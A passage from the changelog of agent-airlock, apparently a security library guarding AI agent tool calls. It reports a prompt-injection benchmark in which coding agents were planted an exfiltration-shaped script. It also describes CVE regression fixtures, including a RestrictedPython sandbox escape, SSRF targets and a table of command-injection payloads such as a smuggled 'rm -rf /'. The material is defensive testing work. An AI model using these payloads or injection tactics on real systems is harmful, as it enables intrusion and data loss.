  All four arms are now zero. `claude-code` 2.1.274 and `codex` 0.154.0 each acted on the
  exfiltration-shaped script 0/36, and on the harmless twin 0/36, for a matrix total of
  0/144. The 2026-08-26 run recorded one benign action by `codex` (1/36), and that single
  event was the only thing making its injected zero a *choice* rather than blanket
  indifference to the channel. It did not reproduce, so neither harness's zero can be read
  as resistance and there is no asymmetry left to test.

  Task completion diverged. `claude-code` finished 72/72 cells; `codex` 0.154.0 managed
  52/72, down from 72/72 on 0.147.0. A cell the agent abandoned never reached the point
  where running the planted script was a choice, so `codex`'s injected zero rests on 24 of
  36 cells, not 36, and its honest upper bound is 13.8% rather than 9.6%. Pooled over the
  60 cells that reached the decision the bound is [0.0%, 6.0%], not [0.0%, 5.1%] over all
  72. Both denominators are published rather than the flattering one.

### Fixed

- **The benchmark's own sanity-check line asserted more than the data supported.** It read
  "so a zero above is a **choice not to run the planted script**, not a harness that never
  started" for every harness unconditionally. That was written when every run completed
  every cell, and it kept asserting the strong reading afterwards. The 2026-09-20 run is
  the first with partial completion, and it printed the claim next to `codex`'s own 52/72.
  The line now names the real denominator when cells did not finish. Both branches are
  pinned by tests, because the defect was that only one existed.

### Added

- **The benchmarks are on the docs site, and the nav gap that hid them is now a build
  failure.** `docs/benchmarks/` held three pages — the multi-harness prompt-injection
  study, the MCP gateway payload gap and the native-gateway head-to-head — that mkdocs
  built and deployed but no nav entry referenced. They were live and reachable only by
  typing the URL, because mkdocs publishes a file whether or not nav mentions it, and a
  page missing from nav is indistinguishable from a working one unless something asserts
  the difference. There is now a `Benchmarks` section in the nav, and
  `scripts/check_benchmark_freshness.py` fails if any file under `docs/benchmarks/` is
  not in it.

  New landing page at `docs/benchmarks/index.md` carrying all seven published rows with
  the date each was last re-run. Those dates also appear in `README.md`, which is where
  the freshness gate reads them, so the gate now asserts the two agree: two dates for one
  run is worse than one stale date, because neither page looks wrong on its own.

  `benchmarks/blockrate/RESULTS.md` and the root `BENCHMARK.md` are now reachable on the
  site without a second copy existing. Both are generated — the first by
  `benchmarks/blockrate/report.py`, the second by `scripts/generate_benchmark.py`, whose
  `--check` is a CI drift gate — so neither could be moved under `docs/` or hand-copied
  there without breaking its generator or creating a fork to drift. They are pulled in
  with `pymdownx.snippets`, which was already enabled, so this needed no new dependency.
  `check_paths` is on, making a moved snippet fail `mkdocs build --strict` rather than
  silently rendering an empty page.

  Cross-tree links in both generated files became absolute. A tree-relative link resolves
  differently depending on whether the file is read at its own path on GitHub or inside
  the docs page that includes it, so it was necessarily dead in one of the two.

## [0.10.7] - 2026-09-19

### Fixed

- **The `[redis]` extra shipped a fakeredis that cannot run the rate limiter's Lua
  script, so the distributed limiter silently degraded to in-memory.**
  `RedisRateLimit` acquires through an `EVAL`'d Lua script, because the
  check-and-decrement has to be atomic across processes for the limiter to mean
  anything. `fakeredis` moved Lua support into a `[lua]` extra, so the declared
  `fakeredis>=2.20` resolved to a build with no `EVAL`. The limiter caught the
  error, logged `redis_rate_limit_script_load_failed` and
  `redis_rate_limit_runtime_fallback_to_memory`, and kept serving — at which point
  two instances no longer share a bucket, which is the entire purpose of the
  distributed limiter. The degradation was a warning, not an error, so nothing
  failed.

  Now `fakeredis[lua]>=2.20`. On a clean `pip install -e ".[dev,redis]"` the old
  declaration resolved to redis 8.1.0 + fakeredis 2.38.0 with no `lupa` and failed
  `test_two_instances_share_one_bucket`; with the marker it resolves `lupa` and all
  30 redis-backed tests pass. The `[lua]` extra exists on every `fakeredis` release
  from the declared 2.20 floor upward, so the floor is unchanged.

- **CI never ran the redis-backed tests, which is why the above survived.**
  `tests/test_redis_rate_limit.py` and `tests/kill_switch/test_kill_switch_wiring.py`
  both open with `pytest.importorskip("fakeredis")`, and the `test` job installed
  `.[dev]`, which carries no redis. Both modules were skipped in CI for their whole
  life: 30 tests that reported as neither passed nor failed. A skipped module and a
  passing one are indistinguishable in the pytest summary line, so the redis ceiling
  lift in #182 merged on a green run that had not imported redis once.

  The `test` job now installs `.[dev,redis]` and asserts the three imports resolve
  before the suite runs, so the extra breaking is a red job rather than a quiet
  return to skipping. `bare-install` is untouched and still installs `-e .` alone,
  so the Pydantic-only core is enforced exactly as before.

- **The CVE watcher read a sink word inside a sentence that exonerated it.**
  `classify_shape()` scanned the whole NVD description for sink words. CVE-2026-59971
  (MySQL MCP Server, CVSS 10.0) matched on exactly one: the word `stdio`, inside
  *"The default stdio transport is not affected."* Neither of its CWEs is
  argument-shaped, so that single word — in a clause stating a component is safe —
  was the sole reason a CRITICAL tracker row opened for a CVE whose defect is a
  missing authentication check. That is the fake backlog `docs/cve-triage.md` exists
  to prevent, produced by the mechanism meant to prevent it.

  The sink scan now skips sentences asserting non-applicability. The rule is narrow
  on purpose: a *mitigation* is not an exoneration, so "stdio-only deployments have
  reduced network reachability" still counts as a live sentence. All ten dispositions
  pinned in `tests/test_cve_watcher.py` are unchanged, and CVE-2026-53710 — which
  carries the same kind of "does not affect" clause — stays a candidate on its
  `subprocess` match. Both directions are pinned in
  `TestASinkWordInsideAnExonerationDoesNotCount`.

### Added

- **CVE-2026-53710 regression fixture** (ContextForge `python_sandbox_server`,
  CVSS 10.0, CWE-94 + CWE-693). RestrictedPython escape: raw `getattr` is exposed
  through `safe_builtins`, and `validate_code` denies *literal* dangerous dunder
  strings, so the advisory's payload assembles those names at runtime, walks the
  class hierarchy and reaches `subprocess.Popen`. `getattr` is already in
  `DEFAULT_EVAL_SINKS`, so this is a second-defence fixture against an existing
  guard, not a new guard.

  What the fixture pins, in both directions, is that the two defences cover
  different halves and neither is complete alone. The advisory payload carries no
  literal `__class__`, which is why upstream's check passed it, and it must still
  spell `getattr(`, which is why `EvalRCEGuard` refuses it. A payload using plain
  attribute access (`"".__class__.__mro__`) calls no sink, so this guard allows it
  and the string denylist is what catches it. The guard's own documented blind spot
  — an attacker who also assembles the *sink* name — is pinned too, rather than
  left implied.

### Changed

- **CVE-2026-59971 dispositioned out of scope** (mysql-mcp-server, CVSS 10.0), with
  the reasoning recorded in the public refusals table in `tests/cves/README.md`.
  The missing authentication, the absent DNS-rebinding protection and the `0.0.0.0`
  bind are all transport-layer defects in another process. The remaining half,
  *"supply a query that reaches cursor.execute(query)"*, is not argument-shaped:
  `execute_sql` declares no restriction on its `query`, so running caller-supplied
  SQL is the tool working as designed and nothing is smuggled past a contract.

  Recorded next to CVE-2026-53710, filed the same day and also CVSS 10.0, because
  the pair makes the line legible. Both have an unauthenticated-HTTP-endpoint half;
  they split on whether the tool declares a restriction the argument then escapes.
  `execute_code` does, so its primitive is in scope. `execute_sql` does not.

  agent-airlock ships the two primitives that would have prevented CVE-2026-59971
  (`validate_bind_address`, `McpOriginHostGuard`), but both are guards for a server
  you build with them, and neither can be retrofitted onto someone else's Starlette
  app. That distinction is stated in the refusal rather than left as an implied
  capability.

- The published CVE counts moved with the new fixture: 46 regression modules, 39 of
  them CVE-numbered, covering 37 distinct CVEs. `docs/cves/index.md` regenerated;
  README and `.claude-plugin/marketplace.json` updated to match, and the assertions
  in `tests/test_cve_catalog_gate.py` moved with them.

## [0.10.6] - 2026-09-16

### Fixed

- **`sandbox=True` skipped the argument contract entirely.** The README's first line
  promises a deny-by-default contract layer. On the sandbox dispatch path that contract did
  not run at all.

  `@Airlock` builds two things at decoration: the undecorated `func`, and
  `validated_func`, the Pydantic-strict wrapper. Four dispatch sites chose between them,
  and all four handed the sandbox the *undecorated* one: `core.py` lines 790 and 802 in the
  async wrapper (airgapped and plain), 912 and 922 in the sync wrapper. Validation happened
  on the way *into* `validated_func`, so a path that never called it never validated.

  What an operator was getting: ghost-argument stripping, because `cleaned_kwargs` is
  computed upstream of the branch, plus the policy, capability, filesystem and budget gates,
  which all run before dispatch. What they were **not** getting: every `Annotated`
  validator. `SafePath` did not reject traversal, `SafeURL` did not reject the cloud
  metadata endpoint, `HandleField` did not reject a handle that was never issued, and strict
  mode did not reject a coerced type. Silently, with no warning, and only when `sandbox=True`
  — which is what you write for a tool dangerous enough to want isolated, so the contract
  went missing exactly where it was most wanted. `SafePath` and `SafeURL` had been in this
  position since they shipped.

  The wrapper could not simply be sent into the VM: it is a closure, the backend is not
  assumed to carry it, and `handles.py` already sets out why the per-run ledger cannot
  travel. So validation is split from execution instead. `validator.create_argument_validator`
  runs the same `validate_call` under the same strict config against a capture function
  carrying `func`'s signature, and returns the validated *values*; the four sites now call it
  first and hand the sandbox those. It is the same machinery rather than a second
  implementation, so the two paths cannot drift. A refusal propagates to the `except
  Exception` those sites already sit inside, so it returns the same `AirlockResponse`, the
  same `BlockReason` and the same `fix_hints` as the local path, and audit records from the
  two paths agree. The non-sandbox path is untouched.

  Annotations are resolved through `get_type_hints(..., include_extras=True)`. Under
  `from __future__ import annotations`, which this codebase mandates and tool authors
  commonly use, `__annotations__` holds strings that the capture function cannot resolve in
  its own module; reading them raw raises `NameError`, and dropping `include_extras` would
  degrade every safe type to its base type and silently enforce nothing.

  **What still does not travel into the VM:** the handle ledger. It is in-process by design
  and validation happens on the parent side of the boundary, before dispatch. Nothing inside
  the sandbox can consult the ledger, mint a handle, or observe a rejection, so a tool that
  needs to *issue* handles from inside the sandbox is still outside what this expresses.
  Shipping the ledger to a remote VM would mean the network call `handles.py` refuses to make.

  `TestSandboxDispatchSkipsTheCheck` pinned the old behaviour and is now
  `TestSandboxDispatchValidatesFirst`, with one case per annotated type and one per dispatch
  site. The blockrate benchmark gained a `sandbox=True` arm that measures the path directly:
  **0/4 contract probes refused before this change, 4/4 after**, with the isolation-backend
  leg reported as not-run rather than folded in when no backend is present.


## [0.10.5] - 2026-09-15

### Added

- **Two CRITICAL triage issues closed in scope, with regression fixtures.** CVE-2026-90898
  (Bifrost, CVSS 9.8) and CVE-2026-57124 (PraisonAI, CVSS 9.8) are both the split
  `docs/cve-triage.md` calls *both*: an unauthenticated HTTP endpoint, which this library
  cannot reach, handing the caller a `command` plus `args` bound for a stdio spawn, which it
  already refuses. The missing auth is out of scope in each; the spawn primitive is the
  CVE-2026-42271 shape, so each gets a second-defence fixture against the existing
  `McpSubprocessArgInjectionGuard` rather than a new guard. Neither preset claims either CVE.

  The two fixtures also pin something the watcher's own tests did not: filed a day apart,
  these records are mirror images of each other. Bifrost carries CWE-284 and CWE-306, neither
  argument-shaped, and was admitted only by the sink word `stdio`. PraisonAI has no sink word
  in its description at all and was admitted only by CWE-78. Each of `classify_shape`'s two
  signals is therefore load-bearing exactly once across the pair, which is the concrete
  argument against simplifying it to one.

  Two integration footguns are asserted rather than described: Bifrost nests the spawn fields
  under `stdio_config`, so handing the guard the whole request body finds nothing to inspect
  and allows it; and Bifrost's `envs` is a list of variable names, not the `env` mapping the
  dangerous-variable check reads, so that leg of CVE-2026-42271 has no analogue there.

### Fixed

- **The CVE catalogue counted 36 rows for 34 CVEs, and the README repeated the number.**
  `docs/cves/index.md` emitted one row per test *module*, and two CVEs are covered by two
  modules each (CVE-2026-30615, CVE-2026-42271). Both appeared twice under different titles.
  Because the anchor is derived from the CVE id, each pair emitted the same `<a id="cve-...">`
  twice and both summary links pointed at it, so one link in each pair necessarily resolved
  to the other row's section, on top of the HTML being invalid.

  `--check` could not see any of it. It compares generated output against committed output,
  and the generator wrote the duplicate into both sides, so the gate was green while the
  artefact was wrong. A row is now one CVE, listing every module behind it, and
  `assert_unique_cve_rows()` runs in every mode including `--write`, so a duplicate cannot be
  written in the first place. `TestOneRowPerCve` covers the anchors, the links and the gate's
  own ability to fail.

  The three counts this touches were being conflated and are now separated: 45 regression
  modules, 38 of them CVE-numbered, covering 36 distinct CVEs. The README quotes the last of
  those and is asserted against the catalogue's row count; `marketplace.json` quotes the first
  two. The old "36" was a module count that happened to equal today's CVE count only because
  the catalogue was double-counting.

### Changed

- **The distribution checklist is off DRAFT and dated.** `docs/launch/distribution-submissions.md`
  had step 1 ticked and step 2 untouched while the README rewrite, the benchmark
  re-measurement and twelve releases shipped past it. All six target lists were re-verified
  live on 2026-09-15 and three no longer resolve: `punkpeye/awesome-mcp-servers` scopes itself
  to "servers ... something you install and run yourself" and points libraries at its
  `awesome-mcp-devtools` sibling, which replaces it; `wong2/awesome-mcp-servers` states it
  does not accept PRs and redirects to a server index this file already names a wrong target;
  and `e2b-dev/awesome-ai-agents` has no security or tooling subsection, which the old row was
  conditional on. The two "search for it" placeholders now name real repositories. Each of the
  four surviving rows carries its exact current section heading, what the list requires, a
  ready-to-paste bullet already in that list's own format, and a state column. The canonical
  one-liner said "A type-checker for AI tool calls" while `pyproject.toml`, the repo
  description and the README hero had all moved to the contract-layer framing; it now matches.

- **CVE-2026-90617 (GH05TCREW PentestAgent, MCP HTTP server) dispositioned out of scope.**
  NVD records it as os command injection reached through `run_task`, and the watcher's shape
  classifier filed it because `run_task` is a genuine registered MCP tool taking
  `{task, target, scope}`, which is the seam this library sits on. The argument does not
  carry the command. `task` is a natural-language prompt; the shell string is authored
  downstream by the LLM and run by `LocalRuntime`'s `asyncio.create_subprocess_shell`, which
  is the product working as designed for a caller that got in. The defect is that the aiohttp
  `/mcp` routes carry no authentication and bind `0.0.0.0:8080` by default. Upstream PR #101
  fixes it with `Authorization: Bearer` middleware plus a `127.0.0.1` default and changes no
  argument or schema. Neither an auth check on someone else's route nor a bind default is
  expressible at the tool-call boundary, so there is no guard and no fixture. The refusal row
  and the reasoning are in `tests/cves/README.md`. No code under `src/` changed.
- Two rotting counts in the same `tests/cves/README.md` section were replaced with the
  structural fact: "all four rows" became "every row", and "the two 2026-09 additions" now
  names the two CVEs it means.

## [0.10.4] - 2026-09-12

### Changed

- **The README was 1,822 lines / 18,206 words / 156 KB. It is now 285 / 2,050 / 17 KB.**

  Measured against comparable projects on the day it was cut, the old one was an outlier by
  an order of magnitude — and the correlation ran the wrong way:

  | project | README words | stars |
  |---|---|---|
  | pydantic | 267 | 28,759 |
  | openai-agents-python | 803 | 29,385 |
  | modelcontextprotocol/python-sdk | 600 | 24,273 |
  | pydantic-ai | 1,762 | 19,877 |
  | e2b-dev/E2B | 390 | 13,762 |
  | guardrails-ai/guardrails | 1,010 | 7,398 |
  | protectai/llm-guard | 502 | 3,205 |
  | **agent-airlock (before)** | **18,206** | — |

  The most-starred projects had the shortest READMEs. Ours was 10x the longest comparable.

  **Length was the symptom; ordering was the disease.** The first thing a visitor read,
  in bold and before any badge, was a paragraph about a head-to-head study that had *not
  been run* — followed by a table of a null result. `pip install` appeared at line 166, the
  first code at line 196, and a table of contents at line 316. Roughly half the file
  (lines 347–1237) was a feature catalogue, and `## Installation` sat at line 1484.

  The rigour is this project's best asset and none of it was removed. It moved: the
  benchmark table keeps every number, every date marker and every caveat that changes how a
  number should be read, and links to the full write-up instead of inlining it. The
  published null result is still in the same table as the wins. `PRIOR_ART.md` — which
  carries the verbatim, gated record of the study with no head-to-head — is linked rather
  than transcribed into the hero.

  Nothing machine-read was lost. Every gate that parses the README still parses it: the
  TEST-BADGE block, the adapter-shipped/example-only split and its module tokens, the
  Complete Examples table and its row count, all six benchmark identifiers with their
  freshness markers, the OWASP ASI and MCP Top-10 matrices with their coverage labels, the
  CVE counts, the version pins and the no-full-conformance caveat.

- **Positioning was inconsistent across surfaces.** `docs/index.md` and `mkdocs.yml`'s
  `site_description` still described "security middleware for MCP servers … 6 layers of
  defense-in-depth", while the README, `pyproject.toml` and the GitHub repo description had
  moved to "a deny-by-default contract layer for AI agent tool calls". The docs homepage and
  the PyPI page made two different first impressions. Realigned on the current framing.

- **`docs/changelog.md` stopped at v0.4.0 "Enterprise"** while the project shipped through
  v0.10.x, so the docs-site nav had a "Changelog" entry pointing at an abandoned-looking
  page. The hand-maintained summary is gone rather than re-synced — a second copy would only
  drift again — and it now points at the gated root `CHANGELOG.md`.

- `SECURITY.md`'s footer said *Last updated: 2026-01-31* while its own audit body was dated
  2026-08-22.

- `[project.urls]` had `Homepage`, `Repository` and `Source` pointing at the **same** GitHub
  URL, rendering as three identical links in the PyPI sidebar. Now one row per destination,
  plus Benchmarks and the CVE catalog.

### Added

- **`tests/test_readme_shape.py`** — a gate on the README itself. Line and word ceilings with
  ~40% headroom, first code block inside the first 50 lines, `pip install` inside the first
  60, no table of contents, and the opening section must not be a disclaimer.

  It exists because this regression is easy and gradual: every individual addition was
  defensible, the file was never rewritten in one sitting, and nothing watched the total.
  It also pins that the honesty section **survives** — cutting 90% of a README is exactly
  when the inconvenient parts get lost, so "Null results are published", "never fabricated"
  and the `PRIOR_ART.md` link are asserted present. Verified by negative control: 6 of its 7
  tests fail against the pre-rewrite README.

- **`CITATION.cff`** — machine-readable citation metadata. GitHub renders a "Cite this
  repository" button from it and Zenodo/academic tooling reads it. It was missing.

- **`.github/dependabot.yml`** — notable by its absence in a security library whose CI runs
  `safety check` and generates an SBOM but never kept its own dependency floors current.
  Deliberately quiet: weekly, grouped, capped at 3 open PRs per ecosystem, because a bot that
  opens twenty PRs teaches you to ignore the bot.

- **`SUPPORT.md`** and **`.github/CODEOWNERS`** — GitHub surfaces the first as a support link
  and uses the second to auto-request a reviewer.

- **Two blind spots closed, both found while auditing what reads the README.**

  `scripts/check_links.py` deliberately skips `#anchor` targets — correct for its job of
  checking that files exist, but it left the README's own navigation unvalidated. Rename a
  heading and the nav strip at the top points at nothing, silently. Now gated, scoped to the
  README: turning it on across all 122 markdown files at once would be a remediation
  project, not a gate.

  Nothing validated the README as the **PyPI long_description**, which is what it is. It
  carries raw HTML (`<div>`, `<sub>`, `<details>`), and a malformed render would have been
  discovered by a human looking at the published project page *after* the release — at which
  point it cannot be amended, because PyPI does not allow re-uploading a version.
  `publish.yml` now runs `twine check dist/*` before upload. Verified passing on both the
  wheel and the sdist for this release.

## [0.10.3] - 2026-09-12

### Fixed

- **The vs_gateway benchmark was about to go stale on a misdiagnosis.** The 2026-09-08
  re-run attempt failed, was honestly recorded as a failure, and concluded that the
  harness's `version: 3` catalog had gone legacy in `docker mcp` v0.43.x — a schema
  migration on Docker's side. The row was left un-dated and was due to trip
  `check_benchmark_freshness --release` on **2026-09-16**.

  That diagnosis was wrong. The schema is fine. `docker mcp gateway run --catalog`
  documents its argument as *"Catalog paths must resolve under
  `~/.docker/mcp/catalogs/`"*, and the harness passed an **absolute path into the
  repo**. Older plugin versions accepted it; v0.43.x resolves it to nothing — and does
  so silently, reporting `Those servers are enabled: echo` and then `0 tools listed`.
  An empty result reads like a finding, which is how it got read.

  Staging that same unmodified catalog under the expected directory lists all ten
  tools. `regen.py` now stages it on every run, so the harness is reproducible on a
  fresh machine and cannot silently measure a stale copy someone left behind.

  **Re-measured, not re-dated. The number did not move:**

  | | 2026-08-17 | 2026-09-12 |
  |---|---|---|
  | `docker mcp` CLI | v0.42.1 | **v0.43.3** |
  | Docker engine | 29.4.3 | **29.7.2** |
  | gateway blocked | 0/12 | **0/12** |
  | airlock blocked | 12/12 | **12/12** |
  | benign false positives | 0/3 both | **0/3 both** |

  The only diff in `gateway_measurement.json` is the date and the two version strings;
  all 15 corpus records still read `PASS`. Both the failed 2026-09-08 entry and its
  wrong diagnosis are left standing in `RESULTS.md` with the correction beside them,
  rather than edited away.

- **Two claim gates that no workflow ran are now wired into CI.**

  `check_benchmark_freshness.py`'s **default** mode — the structural one, whose own
  docstring calls it "safe to run on every commit" — had never been run by anything;
  only `--release` was wired, and only on a published GitHub Release. A benchmark row
  that quietly lost its date marker would have gone unnoticed for exactly the window
  in which an edit could introduce it. `--release` stays release-only, because a row
  legitimately ages between releases.

  `check_changelog.py`'s default mode — a released version must not still have entries
  stranded under `[Unreleased]` — existed only as a Makefile target, i.e. it depended
  on a human remembering. Its `--release` mode stays unwired on purpose: it requires
  `[Unreleased]` to be non-empty and is red by design outside a release window.

## [0.10.2] - 2026-09-12

### Fixed

- **`airlock policy compile` passed off a keyword match as a compilation.** No LLM
  backend ships with the runtime — the registry is empty on a fresh install — so the CLI
  falls back to a built-in stub that recognises three fixed phrases. Anything else fell
  through to a catch-all rule with no relationship to the request, printed as
  authoritative YAML with no provenance:

  ```
  $ airlock policy compile "block any tool that deletes records"
  rules:
    - rule_id: catch_all
      condition: missing_auth_header     # nothing to do with deletes
      action: warn
  ```

  The same three-line rule came back for every unrecognised input; only `description`
  echoed the text. A user could reasonably deploy that believing their English had been
  translated. The CLI now says what produced the output, and says it loudly when nothing
  matched. Notices go to **stderr**, so `compile ... > policy.yaml` still writes a clean
  file. Found by running the command while writing its documentation.

### Added

**The five missing feature doc pages, closing the ROADMAP "Later" item.**

| page | feature |
|---|---|
| `docs/cli/policy-compile-explain.md` | `airlock policy compile / explain` |
| `docs/cli/attest-receipt.md` | `airlock attest receipt` |
| `docs/cli/console.md` | `airlock console` |
| `docs/cli/graph-serve.md` | `airlock graph serve` |
| `docs/cli/studio.md` | `airlock studio` |

Each was written by **running the command and documenting what it did**, not by reading
the source and describing what it should do. That is what surfaced the `policy compile`
defect above.

Each carries an "Honest scope" section naming what the feature does *not* do, because a
doc page that only lists capabilities is how the gap between claim and code opens in the
first place:

- `attest receipt` — **every shipped signer is HMAC-SHA256, including `--kms-stub`.**
  A symmetric MAC means anyone who can verify a receipt can forge one; verification
  proves possession of the shared key, not authorship. There is no KMS or Sigstore
  implementation in this package.
- `graph serve` — live updates are a 5-second client poll, not a push; the queued
  WebSocket transport never landed. The graph shows only calls that reached `@Airlock`.
- `graph serve` / `studio` — `--host 0.0.0.0` binds publicly with **no authentication**.
- `console` — a rehearsal surface; toggling a preset changes what it replays, not what a
  running agent does.

### Changed

- ROADMAP's "Later" doc-pages item closed, with its own count history recorded: it said
  seven, it was five, and the two it mis-listed had shipped pages five days before that
  file was last edited.
- `mkdocs.yml` nav gains a **Framework Integrations** section (the compatibility matrix
  plus the five adapter pages, which were all written and none of them reachable) and the
  five new CLI pages. 49 pages remain outside the nav on purpose — CVE write-ups, launch
  posts, benchmark notes and distribution drafts are reference material, not a guide, and
  burying the guide under them would be the worse failure.

## [0.10.1] - 2026-09-12

### Added

Three CVE regression fixtures, closing the open triage queue. Every disposition is
public on its issue and in `tests/cves/README.md`, because a CVE queue whose closures
are unexplained is worse than one that is simply long.

- **CVE-2026-78575** (HIGH 8.8, CWE-78) — IBM Langflow MCP stdio config takes unvalidated
  command-line arguments. `tests/cves/test_cve_2026_78575_langflow_mcp_stdio.py`, fit
  **partial**.

  The fixture's value is not re-asserting that a stdio spawn is refused; Flowise
  (CVE-2026-40933) and LiteLLM (CVE-2026-42271) already do that. It is that **neither
  stdio guard covers this CVE alone, and they fail in opposite directions**:

  | payload | `StdioCommandInjectionGuard` | `McpSubprocessArgInjectionGuard` |
  |---|---|---|
  | `uvx ... "x.json; rm -rf /"` | **blocks** | allows (command allowlisted) |
  | `/bin/bash -c id` | allows (no metachar) | **blocks** |
  | `python -c "__import__(...)"` | allows (no metachar) | **blocks** |

  The metachar guard is a shell-metacharacter detector, so an interpreter flag walks past
  it — precisely the shape IBM's bulletin describes. The allowlist guard checks the
  *command*, so a metacharacter in an allowlisted launcher's arguments goes through. Run
  together they cover every disclosed shape and still admit a legitimate component;
  `test_running_both_guards_covers_every_disclosed_shape` asserts that end to end so the
  pairing cannot be dropped from a preset as redundant.

- **CVE-2026-19753** (HIGH 7.3, CWE-918) — mcp-rdf-explorer `explore_url` SSRF.
  `tests/cves/test_cve_2026_19753_rdf_explorer_ssrf.py`, fit **strong**: the defect is in
  a named tool argument reaching an outbound fetch, and `SSRFEgressGuard` refuses IMDS,
  loopback, link-local and IPv4-mapped-IPv6 targets while still admitting a real SPARQL
  endpoint.

  This is the CVE the watcher could not see before v0.9.1. The fixture also asserts that
  the triage classifier and the guard now **agree** — a CVE this library refuses should
  not be one its own triage drops.

- **CVE-2026-75062** (CRITICAL 9.2, CWE-95) — Google langfun `lf.query` evaluates
  model-generated Python unsandboxed. `tests/cves/test_cve_2026_75062_langfun_eval.py`,
  fit **partial**.

  `EvalRCEGuard` refuses the disclosed payload shapes and still admits the arithmetic the
  protocol exists for. Partial because langfun's defect is that it calls an evaluator on
  model output *at all* — the missing sandbox is inside langfun, not at a tool-call
  boundary. Where a generated expression crosses a guarded argument it is refused; where
  langfun evaluates internally nothing here is on the path, and no preset changes that.
  Both limits are asserted rather than described.

### Changed

- **CVE-2026-85787** (MEDIUM 6.5, CWE-184, `awslabs.postgres-mcp-server` < 1.1.7) recorded
  as out of scope in `tests/cves/README.md`, citing the precedent already set for its
  sibling CVE-2026-85620: separating a read from a write needs the SQL parsed, the
  Pydantic-only core forbids that dependency, and a regex approximation would be the same
  defect the CVE *is*. Shipping another incomplete denylist and calling it a guard would
  reproduce the vulnerability while claiming to fix it.

- CVE regression counts **40 → 43** and CVE-numbered **33 → 36** in the README, the
  marketplace manifest, and the gate that pins them.

## [0.10.0] - 2026-09-12

### Fixed

- **`[sandbox]` never installed what `sandbox.py` imports.** The extra pinned `e2b` and
  `cloudpickle`, but the code does `from e2b_code_interpreter import Sandbox` — and
  `e2b-code-interpreter` is a **separate PyPI distribution** that `e2b` has never declared
  as a dependency (checked on 1.7.0 and 2.49.1). So `pip install "agent-airlock[sandbox]"`
  produced an install where the E2B path could not work. The tests *skipped* rather than
  failed, which is what hid it. Verified on e2b 2.49.1 + e2b-code-interpreter 2.10.0:
  `E2BBackend.is_available()` is now True and 114 sandbox tests pass.

- **Four extras had ceilings that excluded the current release.** Each was verified by
  installing the real version in a clean venv and running the repo's own tests against it,
  not by reading release notes:

  | extra | was | now | verified on | result |
  |---|---|---|---|---|
  | `pydantic-ai` | `<2.0` | `<3.0` | 2.43.0 | `toolsets` walk unchanged; `output_validate` gone (see below) |
  | `mcp` (fastmcp) | `<3.0` | `<5.0` | 4.0.3 | 24 passed / 1 skipped, same as on 2.14.7 |
  | `claude-agent` | `<0.2.0` | `<0.3.0` | 0.2.152 | whole adapter test module passes unchanged |
  | `sandbox` (e2b) | `<2.0` | `<3.0` | 2.49.1 | 114 sandbox tests pass |

  The `claude-agent` ceiling mattered most: that module's own docstring said the 0.2.x line
  was "intentionally out of scope", while noting Opus 4.7 requires v0.2.111+ — so the extra
  could not install the SDK the current model needs.

  FastMCP 4 does **not** break `secure_tool`; it registers and guards tools on both majors.
  What changed is what `@mcp.tool` *returns* (2.x a `FunctionTool` carrying `.name`, 4.x the
  original function) and the registry accessor (`get_tools` → `list_tools`). Four tests
  asserted the 2.x return shape; they now assert the invariant that actually matters —
  registration with the server — via `_registered_tool_names`, which works on both.

- **`[bench]` pinned `agentdojo` with no version specifier at all**, the only dependency in
  the file with none. Floored at `>=0.1.35`.

- **Three pricing tables disagreed, and the one the benchmark uses was missing the models it
  runs.** Three of the four ids `model_registry_shim.DEFAULT_CURRENT_CLAUDE` registers had
  no entry in `_MODEL_PRICES`, so the Anthropic arm of the cross-family run would have
  recorded **$0.00** — reported as unmeasured rather than free, but still no dollar figure.
  All rates below are read from the
  [official card](https://platform.claude.com/docs/en/about-claude/pricing) on 2026-09-12,
  base input/output per million; caching, Batch, data-residency and fast-mode multipliers
  stack on top and are deliberately not encoded.

  `TestEveryRegisterableModelIsPriced` now fails the next time a model is added to the shim
  without a price, keeping the ordering the benchmark asked for: set list prices before
  spending, not after. It also asserts the resolved *rate*, not merely a non-zero result,
  because `_price_usd` returns on the first `startswith` hit and a bare `claude-opus` key
  would silently price Opus 5 at an older model's rate.

### Added

- **`load_anthropic_pricing()`** and a dated `data/anthropic_pricing_2026_09.json`.
  Snapshots are immutable: when rates move a new file ships and the old one stays
  byte-for-byte, so a receipt written against June prices stays reproducible.
  `load_anthropic_pricing_2026_06()` keeps working and now reads the June file
  **explicitly** rather than "whatever is current", so code pinned to that name keeps the
  rates it was written against. A negative-control test asserts the two snapshots differ.

  The June table was stale on three of its four entries: Opus 4.6 and 4.7 at $15/$75 (now
  $5/$25) and Haiku 4.5 at $0.80/$4 (now $1/$5). That is dated history, not drift, which is
  why it is preserved rather than corrected.

### Changed

- `SUPPORTED_PYDANTIC_AI_VERSIONS` gains `2.43.0` and `SUPPORTED_SDK_VERSIONS` gains
  `0.2.152`, each with a docstring recording what was verified. The PydanticAI entry says
  plainly that 2.x is **not** fully equivalent to the 1.x entries: tool-argument validation
  is identical, model-output sanitisation is unavailable because the hook was removed.
- `benchmarks/agentdojo/RESULTS.md` now carries a cost estimate for the widened run,
  extrapolated from the measured 2026-08-08 figures: roughly **$3–6** for an economy
  three-family run at 163 pairs/arm, **$45–75** with frontier models throughout. Labelled
  an estimate, because the run still has not happened.

## [0.9.1] - 2026-09-12

### Fixed

This release is a claims sweep. Nothing here is a new feature; every entry is a place
where the repo asserted something the code contradicted. A project that gates on its own
claims has to hold itself to that, and an audit found ten that had drifted.

- **The CVE watcher could not see the class it guards.** `ssrf_egress_guard.py` exists
  because of CVE-2026-47390 (CWE-918), yet `cve_watcher.py` classified
  CVE-2026-19753 (mcp-rdf-explorer, CWE-918, HIGH 7.3) as `triage-required` and never
  opened an issue — despite NVD describing it as *"manipulation of the argument `url`"*,
  which is argument-shaped by the watcher's own definition.

  Fixed by adding `manipulation of the argument` to `_SINK_RE`, **not** by adding CWE-918
  to `ARGUMENT_SHAPED_CWES`. That distinction is the substance: the two CWE-918 records in
  the pinned first queue (CVE-2026-18905, CVE-2026-77822) are IBM ContextForge **DNS
  rebinding**, where the supplied URL is legitimate and the network layer betrays it after
  validation. A human dispositioned both `triage-required` and was right; promoting the CWE
  wholesale would have silently overturned them. `TestSsrfArgumentShape` pins both
  directions.

- **`tests/cves/README.md` contradicted its own suite.** It listed CVE-2026-33032 and
  CVE-2026-23744 as "not included in this suite" and carried a section explaining why they
  were untested. Both test files exist and 18 tests pass. They assert *adjacent* primitives
  (`MCPProxyGuard` on the nginx-ui tool inventory; `BindAddressGuard` on the public bind),
  never the missing auth check — so the out-of-scope reasoning was right and only the
